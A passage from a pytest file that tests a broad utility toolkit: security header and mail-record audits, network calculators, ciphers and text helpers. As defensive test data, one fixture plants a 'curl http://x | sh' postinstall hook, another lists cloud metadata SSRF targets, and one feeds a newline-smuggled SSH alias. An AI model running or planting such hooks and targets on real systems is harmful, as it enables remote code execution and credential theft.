    import zipfile
    f = tmp_path / "doc.docx"
    with zipfile.ZipFile(f, "w") as z:
        z.writestr("[Content_Types].xml", "<Types/>")
        z.writestr("docProps/core.xml",
                   '<cp:coreProperties xmlns:cp="x" xmlns:dc="y">'
                   '<dc:creator>Alice</dc:creator><cp:lastModifiedBy>Bob</cp:lastModifiedBy>'
                   '</cp:coreProperties>')
    out = go("office-meta", path=str(f))
    assert "Alice" in out and "Bob" in out
    with pytest.raises(ToolError):
        plain = tmp_path / "p.txt"
        plain.write_text("x")
        go("office-meta", path=str(plain))


def test_idn_homograph():
    out = go("idn-homograph", domain="аpple.com")
    assert "xn--" in out and "U+0430" in out
    assert "no homograph" in go("idn-homograph", domain="apple.com")


def test_email_syntax():
    out = go("email-syntax", domain="x", email="user+tag@example.com") if False else go("email-syntax", email="user+tag@example.com")
    assert "yes" in out and "sub-addressing" in out
    with pytest.raises(ToolError):
        go("email-syntax", email="a@b@c")


def test_spf_lookups():
    out = go("spf-lookups", data="v=spf1 include:a.com include:b.com mx a ~all")
    assert "5 / 10" in out and "Within the limit" in out
    big = "v=spf1 " + " ".join(f"include:x{i}.com" for i in range(12)) + " ~all"
    assert "Over the limit" in go("spf-lookups", data=big)
    with pytest.raises(ToolError):
        go("spf-lookups", data="not spf")


def test_subdomain_permute():
    out = go("subdomain-permute", domain="example.com", extra="custom")
    assert "www.example.com" in out and "custom.example.com" in out
    with pytest.raises(ToolError):
        go("subdomain-permute", domain="nodot", extra="")


def test_dmarc_build():
    out = go("dmarc-build", policy="quarantine", rua="dmarc@x.com", pct="50")
    assert "v=DMARC1" in out and "p=quarantine" in out and "rua=mailto:dmarc@x.com" in out and "pct=50" in out
    with pytest.raises(ToolError):
        go("dmarc-build", policy="reject", rua="notanemail", pct="100")


def test_pmkid():
    out = go("pmkid", data="WPA*01*abcdef0123456789abcdef0123456789*aabbccddeeff*112233445566*4d794e6574")
    assert "aa:bb:cc:dd:ee:ff" in out and "MyNet" in out
    with pytest.raises(ToolError):
        go("pmkid", data="garbage")


def test_deauth_info():
    assert "non-associated" in go("deauth-info", code="7")
    assert "code" in go("deauth-info", code="")
    with pytest.raises(ToolError):
        go("deauth-info", code="abc")


def test_freq_channel():
    assert "channel 6" in go("freq-channel", data="2437")
    assert "5180 MHz" in go("freq-channel", data="36")
    assert "channel 36" in go("freq-channel", data="5180")
    with pytest.raises(ToolError):
        go("freq-channel", data="99999")


def test_channel_plan():
    out = go("channel-plan", aps="4", band="2.4 GHz")
    assert out.count("AP ") >= 4 and "11" in out
    with pytest.raises(ToolError):
        go("channel-plan", aps="0", band="5 GHz")


def test_cve_id():
    out = go("cve-id", data="CVE-2021-44228")
    assert "nvd.nist.gov" in out and "2021" in out
    with pytest.raises(ToolError):
        go("cve-id", data="not-a-cve")


def test_cwe():
    assert "Cross-site scripting" in go("cwe", data="79")
    assert "CWE-89" in go("cwe", data="")
    with pytest.raises(ToolError):
        go("cwe", data="abc")


def test_csp_build():
    out = go("csp-build", strictness="strict (self only)", allow_scripts="", frame="no (clickjacking-safe)")
    assert "default-src 'self'" in out and "object-src 'none'" in out and "frame-ancestors 'none'" in out


def test_hsts():
    assert "max-age=63072000; includeSubDomains; preload" in go("hsts", data="63072000", subdomains="yes", preload="yes")
    assert "under 180 days" in go("hsts", data="max-age=100", subdomains="no", preload="no")
    with pytest.raises(ToolError):
        go("hsts", data="abc", subdomains="no", preload="no")


def test_ssrf_targets():
    out = go("ssrf-targets", allowed="yes")
    assert "169.254.169.254" in out and "metadata.google.internal" in out
    with pytest.raises(ToolError):
        go("ssrf-targets", allowed="no")


def test_port_exposure():
    out = go("port-exposure", data="22 80 3389 6379 443")
    assert "RDP" in out and "Redis" in out
    assert "none are on the never-expose" in go("port-exposure", data="80 443")
    with pytest.raises(ToolError):
        go("port-exposure", data="no ports here")


def test_security_headers():
    out = go("security-headers", data="Content-Type: text/html\nX-Frame-Options: DENY\nServer: nginx/1.2")
    assert "Grade:" in out and "content-security-policy" in out and "MISSING" in out


def test_docker_socket():
    out = go("docker-socket")
    assert "docker.sock" in out.lower() or "Docker" in out


@pytest.mark.skipif(__import__("os").name == "nt", reason="Linux only")
def test_tmp_sticky():
    out = go("tmp-sticky")
    assert "/tmp" in out and "sticky" in out


def test_sshd_audit(tmp_path):
    cfg = tmp_path / "sshd_config"
    cfg.write_text("PermitRootLogin yes\nPasswordAuthentication yes\nX11Forwarding yes\n")
    out = go("sshd-audit", path=str(cfg))
    assert "permitrootlogin = yes" in out and "review" in out
    with pytest.raises(ToolError):
        go("sshd-audit", path=str(tmp_path / "nope"))


def test_shell_rc_audit():
    assert "startup files" in go("shell-rc-audit", who="me")


def test_mac_format():
    out = go("mac-format", mac="aabb.ccdd.eeff")
    assert "aa:bb:cc:dd:ee:ff" in out and "AA:BB:CC" in out and "locally administered" in out
    with pytest.raises(ToolError):
        go("mac-format", mac="xyz")


def test_cidr_contains():
    assert "YES" in go("cidr-contains", ip="10.1.2.3", cidr="10.0.0.0/8")
    assert "NO" in go("cidr-contains", ip="11.1.2.3", cidr="10.0.0.0/8")
    with pytest.raises(ToolError):
        go("cidr-contains", ip="bad", cidr="10.0.0.0/8")


def test_ip_range_to_cidr():
    out = go("ip-range-to-cidr", start="192.168.1.10", end="192.168.1.40")
    assert "192.168.1.10/31" in out and "192.168.1.40/32" in out
    with pytest.raises(ToolError):
        go("ip-range-to-cidr", start="192.168.1.40", end="192.168.1.10")


def test_hostname_check():
    assert "Valid hostname" in go("hostname-check", host="my-host.example.com")
    assert "hyphen" in go("hostname-check", host="-bad.example.com") or "other than" in go("hostname-check", host="-bad.example.com")


def test_port_expand():
    out = go("port-expand", spec="22,80,8000-8002")
    assert "SSH remote shell" in out and "8002" in out
    assert len(go("port-expand", spec="top20").splitlines()) > 10
    with pytest.raises(ToolError):
        go("port-expand", spec="abc")


def test_ttl_os():
    assert "Linux" in go("ttl-os", ttl="54") and "10" in go("ttl-os", ttl="54")
    assert "Windows" in go("ttl-os", ttl="120")
    with pytest.raises(ToolError):
        go("ttl-os", ttl="999")


def test_rsa_tool():
    out = go("rsa-tool", n="3233", e="17", c="2790")
    assert "private exponent d" in out and "2753" in out and "61" in out
    with pytest.raises(ToolError):
        go("rsa-tool", n="2", e="17", c="")


def test_crc():
    out = go("crc", data="123456789", data_format="text")
    assert "cbf43926" in out


def test_pbkdf2():
    out = go("pbkdf2", password="password", salt="salt", iterations="1", hash="sha1", dklen="20")
    assert "0c60c80f961f0e71f3a9b524af6012062fe037a6" in out
    with pytest.raises(ToolError):
        go("pbkdf2", password="x", salt="y", iterations="abc", hash="sha1", dklen="20")


def test_caesar_brute():
    out = go("caesar-brute", data="KHOOR")
    assert "HELLO" in out


def test_rc4():
    enc = go("rc4", data="Plaintext", rc4key="Key", mode="encrypt")
    assert enc == "bbf316e8d940af0ad3"
    assert go("rc4", data=enc, rc4key="Key", mode="decrypt") == "Plaintext"
    with pytest.raises(ToolError):
        go("rc4", data="x", rc4key="", mode="encrypt")


def test_hash_all():
    out = go("hash-all", data="abc", data_format="text")
    assert "900150983cd24fb0d6963f7d28e17f72" in out and "a9993e364706816aba3e25717850c26c9cd0d89d" in out


def test_number_format():
    out = go("number-format", data="1048576")
    assert "1,048,576" in out and "1.00 MiB" in out and "0x100000" in out
    with pytest.raises(ToolError):
        go("number-format", data="notanumber")


def test_set_ops():
    assert go("set-ops", data="a\nb\nc", other="b\nc\nd", op="common (intersection)").endswith("b\nc")
    assert "a" in go("set-ops", data="a\nb", other="b", op="only in first")


def test_table_format():
    out = go("table-format", data="a,b\n1,2", delim="auto")
    assert "a" in out and "b" in out and "1" in out


def test_json_sort():
    assert go("json-sort", data='{"b":1,"a":2}') == '{\n  "a": 2,\n  "b": 1\n}'


def test_ascii_table():
    out = go("ascii-table")
    assert "0x41" in out and "0x20" in out


def test_mime_type():
    assert "application/pdf" in go("mime-type", data=".pdf")
    assert go("mime-type", data="image/png").count(".png") == 1 or ".png" in go("mime-type", data="image/png")


def test_stats():
    out = go("stats", data="1 2 3 4 5")
    assert "mean" in out and "median" in out
    with pytest.raises(ToolError):
        go("stats", data="no numbers")


def test_histogram():
    out = go("histogram", data="x\nx\ny")
    assert "2 distinct" in out and "x" in out


def test_transpose():
    assert go("transpose", data="a,b\n1,2") == "a,1\nb,2"


def test_sample():
    out = go("sample", data="a\nb\nc\nd\ne", count="2")
    assert len(out.splitlines()) == 2
    with pytest.raises(ToolError):
        go("sample", data="", count="2")


def test_case_convert():
    assert go("case-convert", data="helloWorldFoo", style="snake_case") == "hello_world_foo"
    assert go("case-convert", data="hello world foo", style="PascalCase") == "HelloWorldFoo"
    assert go("case-convert", data="myVar", style="CONSTANT_CASE") == "MY_VAR"
    with pytest.raises(ToolError):
        go("case-convert", data="", style="snake_case")


def test_whitespace():
    out = go("whitespace", data="a  \n\n\n\tb", tabs="tabs to spaces", width=4)
    assert "a\n\n    b" == out


def test_strip_ansi():
    assert go("strip-ansi", data="\x1b[31mred\x1b[0m") == "red"


def test_reverse():
    assert go("reverse", data="abc", by="characters") == "cba"
    assert go("reverse", data="abc def", by="words") == "def abc"
    assert go("reverse", data="a\nb", by="lines") == "b\na"


def test_extract_numbers():
    out = go("extract-numbers", data="3 apples, 4.5 kg, -2 deg")
    assert "3 numbers" in out and "4.5" in out and "-2" in out
    with pytest.raises(ToolError):
        go("extract-numbers", data="no digits")


def test_wrap():
    out = go("wrap", data="one two three four five", width=10)
    assert all(len(ln) <= 10 for ln in out.splitlines())


def test_sort_natural():
    assert go("sort-natural", data="item10\nitem2\nitem1", order="ascending") == "item1\nitem2\nitem10"
    assert go("sort-natural", data="item1\nitem2", order="descending") == "item2\nitem1"


def test_cron_make():
    assert go("cron-make", minute="0", hour="3", dom="*", month="*", dow="1").startswith("0 3 * * 1")
    with pytest.raises(ToolError):
        go("cron-make", minute="99", hour="*", dom="*", month="*", dow="*")


def test_ssh_config():
    out = go("ssh-config", alias="web", hostname="1.2.3.4", user="root", port="22", identityfile="~/.ssh/id")
    assert "Host web" in out and "HostName 1.2.3.4" in out
    with pytest.raises(ToolError):
        go("ssh-config", alias="web", hostname="1.2.3.4", user="root", port="0", identityfile="")


def test_nanoid():
    assert len(go("nanoid", length="10", count="1")) == 10
    with pytest.raises(ToolError):
        go("nanoid", length="0", count="1")


def test_random_bytes():
    assert len(go("random-bytes", count="8", format="hex")) == 16
    assert "=" not in go("random-bytes", count="8", format="base64url")


def test_uuid5():
    assert go("uuid5", namespace="DNS", name="example.com") == "cfbff0d1-9375-5685-968c-48ce8b15ae17"


def test_slugify():
    assert go("slugify", data="Héllo, World! 2026") == "hello-world-2026"
    with pytest.raises(ToolError):
        go("slugify", data="!!!")


def test_password_batch():
    out = go("password-batch", length="12", count="3", symbols="no")
    assert len(out.splitlines()) == 3 and all(len(p) == 12 for p in out.splitlines())


def test_serial_key():
    out = go("serial-key", groups="2", size="4", count="1")
    assert re.fullmatch(r"[A-Z0-9]{4}-[A-Z0-9]{4}", out)


def test_numeric_pin():
    out = go("numeric-pin", length="4", count="2")
    assert len(out.splitlines()) == 2 and all(p.isdigit() and len(p) == 4 for p in out.splitlines())


def test_random_ip():
    out = go("random-ip", count="3", cidr="10.0.0.0/24")
    import ipaddress
    assert all(ipaddress.ip_address(ln) in ipaddress.ip_network("10.0.0.0/24") for ln in out.splitlines())
    with pytest.raises(ToolError):
        go("random-ip", count="3", cidr="bad")


def test_hosts_block():
    out = go("hosts-block", data="ads.example.com\nhttp://bad.test/x", target="0.0.0.0")
    assert "0.0.0.0 ads.example.com" in out and "0.0.0.0 bad.test" in out
    with pytest.raises(ToolError):
        go("hosts-block", data="not a domain", target="0.0.0.0")


def test_temp_convert():
    assert "212.00 °F" in go("temp-convert", value="100", unit="C")
    with pytest.raises(ToolError):
        go("temp-convert", value="-300", unit="C")


def test_data_size():
    out = go("data-size", value="1", unit="GiB")
    assert "1,073,741,824" in out


def test_angle_convert():
    assert "3.14159" in go("angle-convert", value="180", unit="deg")


def test_roman():
    assert go("roman", value="2026") == "MMXXVI"
    assert go("roman", value="MMXXVI") == "2026"
    with pytest.raises(ToolError):
        go("roman", value="IIII")


def test_gcd_lcm():
    out = go("gcd-lcm", data="12 18 24")
    assert "GCD = 6" in out and "LCM = 72" in out


def test_prime_factor():
    out = go("prime-factor", value="360")
    assert "2^3" in out and "3^2" in out and "5" in out


def test_percent_change():
    out = go("percent-change", old="80", new="100")
    assert "+25.00%" in out
    with pytest.raises(ToolError):
        go("percent-change", old="0", new="5")


def test_ratio_simplify():
    assert "16:9" in go("ratio-simplify", a="1920", b="1080")


def test_compound_interest():
    out = go("compound-interest", principal="1000", rate="5", years="10", periods="12")
    assert "1,647" in out


def test_si_prefix():
    out = go("si-prefix", value="1", unit="k")
    assert "1000" in out


def test_fuel_economy():
    out = go("fuel-economy", value="8", unit="L/100km")
    assert "29.40" in out


def test_bmi():
    out = go("bmi", weight="70", height="175")
    assert "22.9" in out and "normal" in out


def test_tip_split():
    out = go("tip-split", bill="60", tip="15", people="3")
    assert "23.00" in out


def test_date_diff():
    out = go("date-diff", start="2026-01-01", end="2026-12-31")
    assert "364 days" in out


def test_weekday():
    assert "Monday" in go("weekday", value="2026-12-14")


def test_quadratic():
    out = go("quadratic", a="1", b="-3", c="2")
    assert "x1 = 2" in out and "x2 = 1" in out


def test_sci_notation():
    out = go("sci-notation", value="0.00012345")
    assert "1.2345e-4" in out


def test_color_blend():
    assert "#800080" in go("color-blend", a="#ff0000", b="#0000ff", ratio="50")


def test_titlecase():
    assert go("titlecase", data="the lord of the rings") == "The Lord of the Rings"


def test_lorem():
    out = go("lorem", data="", count="5") if False else go("lorem", count="5")
    assert out.startswith("Lorem") and out.endswith(".")


def test_pig_latin():
    assert go("pig-latin", data="hello apple") == "ellohay appleway"


def test_acronym():
    assert go("acronym", data="Portable Document Format") == "PDF"


def test_indent():
    assert go("indent", data="a\nb", mode="add", spaces="2") == "  a\n  b"
    assert go("indent", data="    a\n  b", mode="remove", spaces="2") == "  a\nb"


def test_line_numbers():
    out = go("line-numbers", data="a\nb", start="1")
    assert out == "1  a\n2  b"


def test_unique_words():
    out = go("unique-words", data="cat dog cat bird")
    assert "3 distinct of 4 total" in out and "bird" in out


def test_repeat():
    assert go("repeat", data="x", times="3", sep="none") == "xxx"


def test_leet():
    assert go("leet", data="leet", mode="encode") == "1337"


def test_truncate():
    out = go("truncate", data="the quick brown fox jumps", width="12")
    assert out.endswith("…") and len(out) <= 13


def test_trim_lines():
    assert go("trim-lines", data="a  \n\n\n\nb") == "a\n\nb"


def test_center_text():
    assert go("center-text", data="hi", width="6") == "  hi  "


def test_sentence_case():
    assert go("sentence-case", data="hello. world here.") == "Hello. World here."


def test_blockquote():
    assert go("blockquote", data="a\nb") == "> a\n> b"


def test_morse():
    assert go("morse", data="SOS", mode="encode") == "... --- ..."
    assert go("morse", data="... --- ...", mode="decode") == "sos"


def test_base36():
    assert go("base36", value="1295", mode="encode") == "zz"
    assert go("base36", value="zz", mode="decode") == "1295"


def test_base62():
    enc = go("base62", value="123456", mode="encode")
    assert go("base62", value=enc, mode="decode") == "123456"


def test_gray_code():
    assert "7" in go("gray-code", value="5", mode="to-gray")
    assert "5" in go("gray-code", value="7", mode="from-gray")


def test_zigzag_varint():
    assert go("zigzag-varint", value="-5", mode="encode") == "9"
    assert go("zigzag-varint", value="9", mode="decode") == "-5"


def test_a1z26():
    assert go("a1z26", data="abc", mode="encode") == "1-2-3"
    assert go("a1z26", data="1-2-3", mode="decode") == "abc"


def test_baconian():
    enc = go("baconian", data="hi", mode="encode")
    assert go("baconian", data=enc, mode="decode") == "hi"


def test_polybius():
    assert go("polybius", data="hi", mode="encode") == "23 24"
    assert go("polybius", data="23 24", mode="decode") == "hi"


def test_affine():
    enc = go("affine", data="HELLO", a="5", b="8", mode="encode")
    assert go("affine", data=enc, a="5", b="8", mode="decode") == "HELLO"
    with pytest.raises(ToolError):
        go("affine", data="x", a="2", b="1", mode="encode")


def test_scytale():
    enc = go("scytale", data="WEAREDISCOVERED", cols="4", mode="encode")
    assert go("scytale", data=enc, cols="4", mode="decode") == "WEAREDISCOVERED"


def test_unix_time():
    assert go("unix-time", value="1970-01-01T00:00:00", mode="to-epoch") == "0"
    assert "1970" in go("unix-time", value="0", mode="from-epoch")


def test_damm():
    out = go("damm", value="572", mode="generate")
    full = out.split()[0]
    assert go("damm", value=full, mode="validate") == "valid"


def test_verhoeff():
    out = go("verhoeff", value="236", mode="generate")
    full = out.split()[0]
    assert go("verhoeff", value=full, mode="validate") == "valid"


def test_hamming74():
    enc = go("hamming74", value="1011", mode="encode")
    assert go("hamming74", value=enc, mode="decode") == "1011"
    flipped = ("1" if enc[0] == "0" else "0") + enc[1:]
    assert go("hamming74", value=flipped, mode="decode").startswith("1011")


def test_manchester():
    assert go("manchester", value="1011", mode="encode") == "10011010"
    assert go("manchester", value="10011010", mode="decode") == "1011"


def test_sequence():
    assert go("sequence", start="0", step="5", count="4", sep="comma") == "0, 5, 10, 15"


def test_color_gradient():
    out = go("color-gradient", a="#ff0000", b="#0000ff", steps="3").splitlines()
    assert out[0] == "#ff0000" and out[-1] == "#0000ff" and out[1] == "#800080"


def test_license_header():
    out = go("license-header", holder="Botond", year="2026", license="MIT", comment="hash (#)")
    assert "# Copyright (c) 2026 Botond" in out and "SPDX-License-Identifier: MIT" in out


def _luhn_ok(num):
    total = 0
    for i, ch in enumerate(reversed(num)):
        d = int(ch)
        if i % 2 == 1:
            d *= 2
            if d > 9:
                d -= 9
        total += d
    return total % 10 == 0


def test_test_card():
    card = go("test-card", brand="Visa (4)", count="1").splitlines()[0]
    assert card.startswith("4") and len(card) == 16 and _luhn_ok(card)


def test_test_iban():
    iban = go("test-iban", country="DE", length="18").splitlines()[0]
    assert iban.startswith("DE") and len(iban) == 22
    rearranged = iban[4:] + iban[:4]
    numeric = "".join(str(ord(c) - 55) if c.isalpha() else c for c in rearranged)
    assert int(numeric) % 97 == 1


def test_dice_roll():
    out = go("dice-roll", notation="3d6")
    assert "total:" in out
    with pytest.raises(ToolError):
        go("dice-roll", notation="d6")


def test_coin_flip():
    out = go("coin-flip", count="10").splitlines()[0]
    assert len(out) == 10 and set(out) <= {"H", "T"}


def test_random_colors():
    out = go("random-colors", count="5").splitlines()
    assert len(out) == 5 and all(re.fullmatch(r"#[0-9a-f]{6}", c) for c in out)


def test_sample_emails():
    out = go("sample-emails", count="3").splitlines()
    assert len(out) == 3 and all(e.endswith("@example.com") for e in out)


def test_random_pick():
    out = go("random-pick", data="a\nb\nc", count="2").splitlines()
    assert len(out) == 2 and set(out) <= {"a", "b", "c"} and len(set(out)) == 2


def test_line_count(tmp_path):
    f = tmp_path / "a.txt"
    f.write_text("one two\nthree\n")
    out = go("line-count", path=str(f))
    assert "lines" in out and "words" in out and "3" in out


def test_head_tail(tmp_path):
    f = tmp_path / "a.txt"
    f.write_text("\n".join(str(i) for i in range(20)))
    assert go("head-tail", path=str(f), end="head", n="3") == "0\n1\n2"
    assert go("head-tail", path=str(f), end="tail", n="2") == "18\n19"


def test_find_text(tmp_path):
    f = tmp_path / "a.txt"
    f.write_text("alpha\nBETA\ngamma")
    out = go("find-text", path=str(f), pattern="beta", case="ignore")
    assert "2: BETA" in out


def test_largest_files(tmp_path):
    (tmp_path / "big.bin").write_bytes(b"x" * 1000)
    (tmp_path / "small.bin").write_bytes(b"x" * 10)
    out = go("largest-files", path=str(tmp_path), n="5")
    assert out.index("big.bin") < out.index("small.bin")


def test_empty_files(tmp_path):
    (tmp_path / "empty.txt").write_text("")
    (tmp_path / "full.txt").write_text("x")
    out = go("empty-files", path=str(tmp_path))
    assert "empty.txt" in out and "full.txt" not in out


def test_duplicate_names(tmp_path):
    (tmp_path / "a").mkdir()
    (tmp_path / "b").mkdir()
    (tmp_path / "a" / "same.txt").write_text("1")
    (tmp_path / "b" / "same.txt").write_text("2")
    out = go("duplicate-names", path=str(tmp_path))
    assert "same.txt" in out


def test_path_split():
    out = go("path-split", path="/home/user/archive.tar.gz")
    assert "archive.tar" in out and ".tar.gz" in out


def test_glob_match():
    assert "MATCH" in go("glob-match", path="src/ego/app.py", pattern="src/**/*.py")
    assert "no match" in go("glob-match", path="src/ego/app.js", pattern="src/**/*.py")


def test_dir_tree(tmp_path):
    (tmp_path / "sub").mkdir()
    (tmp_path / "sub" / "x.txt").write_text("1")
    out = go("dir-tree", path=str(tmp_path), depth="3")
    assert "sub/" in out and "x.txt" in out


def test_frontmatter(tmp_path):
    f = tmp_path / "p.md"
    f.write_text("---\ntitle: Hello\ntags: a\n---\n\nbody")
    out = go("frontmatter", path=str(f))
    assert "YAML" in out and "title: Hello" in out


def test_long_lines(tmp_path):
    f = tmp_path / "a.txt"
    f.write_text("short\n" + "x" * 50 + "\nok")
    out = go("long-lines", path=str(f), width="20")
    assert "1 lines over 20" in out and "50" in out


def test_indent_detect(tmp_path):
    f = tmp_path / "a.py"
    f.write_text("def f():\n    x = 1\n    y = 2\n")
    out = go("indent-detect", path=str(f))
    assert "spaces" in out and "4" in out


def test_wildcard_mask():
    out = go("wildcard-mask", value="/24")
    assert "255.255.255.0" in out and "0.0.0.255" in out


def test_mac_eui64():
    out = go("mac-eui64", mac="00:1a:2b:3c:4d:5e")
    assert "ff:fe" in out and "fe80::" in out


def test_port_tier():
    assert "well-known" in go("port-tier", port="80")
    assert "dynamic" in go("port-tier", port="50000")


def test_ipv4_in_ipv6():
    out = go("ipv4-in-ipv6", ip="192.0.2.1")
    assert "::ffff:192.0.2.1" in out and "2002:c000:201::" in out


def test_ip_distance():
    out = go("ip-distance", a="10.0.0.1", b="10.0.0.10")
    assert "10 addresses" in out


def test_netmask_table():
    out = go("netmask-table", prefix="24")
    assert "255.255.255.0" in out and "254" in out


def test_url_build():
    out = go("url-build", scheme="https", host="example.com", port="", path="/search", query="q=cats\npage=2")
    assert out == "https://example.com/search?q=cats&page=2"


def test_http_date():
    assert go("http-date", value="Sun, 06 Nov 1994 08:49:37 GMT", mode="to-epoch") == "784111777"
    assert "1994" in go("http-date", value="784111777", mode="from-epoch")


def test_user_agent_parse():
    out = go("user-agent-parse", data="Mozilla/5.0 (Windows NT 10.0) AppleWebKit/537.36 Chrome/120.0 Safari/537.36")
    assert "Chrome" in out and "Windows" in out


def test_ip_in_cidrs():
    out = go("ip-in-cidrs", ip="10.0.5.7", cidrs="10.0.0.0/8\n192.168.0.0/16")
    assert "10.0.0.0/8" in out


def test_reverse_dns_name():
    assert go("reverse-dns-name", ip="192.0.2.5") == "5.2.0.192.in-addr.arpa"


def test_domain_validate():
    out = go("domain-validate", domain="mail.example.co.uk")
    assert "yes" in out and "uk" in out


def test_url_normalize():
    assert go("url-normalize", url="HTTP://Example.com:80/a/./b/../c?b=2&a=1") == "http://example.com/a/c?a=1&b=2"


def test_mailto_build():
    out = go("mailto-build", to="hi@example.com", subject="Hello", body="hi there", cc="")
    assert out.startswith("mailto:hi@example.com?") and "subject=Hello" in out and "body=hi%20there" in out


def test_email_split():
    out = go("email-split", email="John.Doe+news@gmail.com")
    assert "news" in out and "johndoe@gmail.com" in out


def test_cookie_header():
    out = go("cookie-header", data="session=abc; theme=dark")
    assert "session" in out and "dark" in out


def test_dmarc_parse():
    out = go("dmarc-parse", data="v=DMARC1; p=reject; pct=100")
    assert "policy" in out and "reject" in out


def test_spf_parse():
    out = go("spf-parse", data="v=spf1 include:_spf.google.com ~all")
    assert "softfail" in out and "all" in out


def test_robots_parse():
    out = go("robots-parse", data="User-agent: *\nDisallow: /admin\nSitemap: https://e.com/s.xml")
    assert "/admin" in out and "Sitemap" in out


def test_env_get():
    os.environ["EGO_TEST_VAR"] = "hello"
    assert "hello" in go("env-get", name="EGO_TEST_VAR")
    assert "not set" in go("env-get", name="EGO_DEFINITELY_UNSET_XYZ")


def test_unit_parse():
    out = go("unit-parse", data="[Unit]\nDescription=Demo\n\n[Service]\nExecStart=/bin/true")
    assert "[Service]" in out and "ExecStart = /bin/true" in out


def test_hosts_parse():
    out = go("hosts-parse", data="192.168.1.5 nas\n192.168.1.6 nas")
    assert "duplicate hostnames: nas" in out


def test_whoami():
    out = go("whoami")
    assert "python" in out and "pid" in out


def test_signal_list():
    out = go("signal-list", filter="TERM")
    assert "SIGTERM" in out


def test_exit_code():
    assert "SIGKILL" in go("exit-code", code="137")
    assert "success" in go("exit-code", code="0")
    assert "not found" in go("exit-code", code="127")


def test_permission_bits():
    assert "rw-r--r--" in go("permission-bits", value="0644")
    assert "0644" in go("permission-bits", value="rw-r--r--")
    assert "4755" in go("permission-bits", value="rwsr-xr-x")


def test_umask_explain():
    out = go("umask-explain", value="022")
    assert "0644" in out and "0755" in out


def test_csp_parse():
    out = go("csp-parse", data="default-src 'self'; script-src 'self' 'unsafe-inline'")
    assert "unsafe-inline" in out


def test_capability_explain():
    out = go("capability-explain", name="CAP_SYS_ADMIN")
    assert "root" in out.lower()


def test_password_policy():
    out = go("password-policy", password="Abcdef123!xyz", min_length="12", require="upper+lower+digit+symbol")
    assert "PASSED" in out
    assert "FAILED" in go("password-policy", password="short", min_length="12", require="any")


def test_hsts_parse():
    out = go("hsts-parse", data="max-age=31536000; includeSubDomains; preload")
    assert "preload" in out and "yes" in out


def test_anagram_and_palindrome():
    assert "yes" in go("anagram", a="Listen", b="Silent")
    assert "only in second: d" in go("anagram", a="abc", b="abd")
    assert "Palindrome: yes" in go("palindrome", data="A man, a plan, a canal: Panama")


def test_text_chunks_fit_limit():
    out = go("text-chunks", data="word " * 50, limit="40", counter="i/n").split("\n\n")
    assert all(len(c) <= 40 for c in out) and out[-1].endswith(f"({len(out)}/{len(out)})")


def test_unicode_normalize():
    assert "fié" in go("unicode-normalize", data="ﬁé")


def test_line_filter():
    assert go("line-filter", data="a\nb\nab", pattern="a", mode="drop matching", how="substring") == "b"
    assert go("line-filter", data="x1\ny\nx2", pattern=r"x\d", mode="keep matching", how="regex") == "x1\nx2"


def test_sms_length():
    assert "GSM-7" in go("sms-length", data="x" * 161) and "segments: 2" in go("sms-length", data="x" * 161)
    assert "UCS-2" in go("sms-length", data="ő")


def test_heading_numbers_skip_code():
    out = go("heading-numbers", data="# A\n## B\n```\n# no\n```\n## 3. C\n# D")
    assert out.splitlines() == ["# 1. A", "## 1.1. B", "```", "# no", "```", "## 1.2. C", "# 2. D"]


def test_percentile_and_moving_average():
    out = go("percentile", data="1 2 3 4 5 6 7 8 9 100", points="50")
    assert "5.5" in out and "outliers (1.5×IQR): 100" in out
    assert "4" in go("moving-average", data="1 2 3 4 5", window="3").splitlines()[-1]


def test_age_and_time_add():
    out = go("age", born="2008-02-29", on="2026-12-14")
    assert "18 years, 9 months, 15 days" in out and "2027-02-28" in out
    assert "2026-12-13 17:30:00" in go("time-add", start="2026-12-14 18:00", duration="-1d 30m")
    with pytest.raises(ToolError):
        go("time-add", start="now", duration="5x")


def test_matrix():
    assert "determinant: 5" in go("matrix", data="2 1\n1 3", op="determinant")
    assert "3/5" in go("matrix", data="2 1\n1 3", op="inverse")
    assert "rank: 1" in go("matrix", data="1 2\n2 4", op="rank")
    with pytest.raises(ToolError):
        go("matrix", data="1 2\n2 4", op="inverse")


def test_utf_bytes_bcd_endian():
    assert "c5 91" in go("utf-bytes", data="ő")
    assert "01 23 45" in go("bcd", data="12345", mode="digits → BCD")
    assert "Not valid BCD" in go("bcd", data="f1", mode="BCD → digits")
    assert "1065353216" in go("endian", data="00 00 80 3f")


def test_generators():
    assert ".env" in go("gitignore", lang="python")
    assert "User-agent: GPTBot" in go("robots-make", policy="block AI crawlers", disallow="/admin/", sitemap="")
    out = go("ssh-host-entry", alias="pi", hostname="10.0.0.2", user="me", port="2222", identity="", jump="")
    assert "Port 2222" in out and "HostName 10.0.0.2" in out
    with pytest.raises(ToolError):
        go("ssh-host-entry", alias="pi\nHost x", hostname="h", user="", port="22", identity="", jump="")
    assert "1.5.0" in go("semver-bump", version="1.4.2", preid="rc")
    assert "2.0.0-rc.2" in go("semver-bump", version="2.0.0-rc.1", preid="rc")


def test_sums_verify(tmp_path):
    (tmp_path / "a.txt").write_bytes(b"a")
    good = hashlib.sha256(b"a").hexdigest()
    (tmp_path / "SUMS").write_bytes(f"{good}  a.txt\n{'0' * 64}  gone.txt\n".encode())
    out = go("sums-verify", sums=str(tmp_path / "SUMS"))
    assert "1 OK, 1 failed" in out and "MISSING" in out


def test_dependency_audits(tmp_path):
    (tmp_path / "r.txt").write_bytes(b"requests\nDjango==4.2\n--extra-index-url https://x\n")
    out = go("requirements-audit", req=str(tmp_path / "r.txt"))
    assert "no version" in out and "dependency confusion" in out
    (tmp_path / "p.json").write_bytes(b'{"scripts":{"postinstall":"curl http://x | sh"},"dependencies":{"a":"*"}}')
    out = go("package-json-audit", pkg=str(tmp_path / "p.json"))
    assert "pipes into a shell" in out and "any version" in out


def test_machine_info_tools_run():
    assert "setting" in go("locale-info")
    assert "range:" in go("port-range")
    go("cpu-freq") if os.name == "nt" or Path("/sys/devices/system/cpu").exists() else None


def test_cache_control():
    out = go("cache-control", data="Cache-Control: public, max-age=600\nSet-Cookie: a=b")
    assert "fresh for 600 s" in out and "Set-Cookie" in out


def test_zone_lint():
    zone = ("$ORIGIN example.com.\n@ IN SOA ns1.example.com. a.example.com. ( 2026121401 3600 600 86400 300 )\n"
            "@ IN NS ns1.example.com.\nwww IN CNAME example.com\nwww IN A 1.2.3.4\n")
    out = go("zone-lint", data=zone)
    assert "no $TTL" in out and "CNAME next to other" in out and "trailing dot" in out


def test_caa_and_permissions_policy():
    out = go("caa", data='0 issue "letsencrypt.org"')
    assert "letsencrypt.org may issue" in out and "no iodef" in out
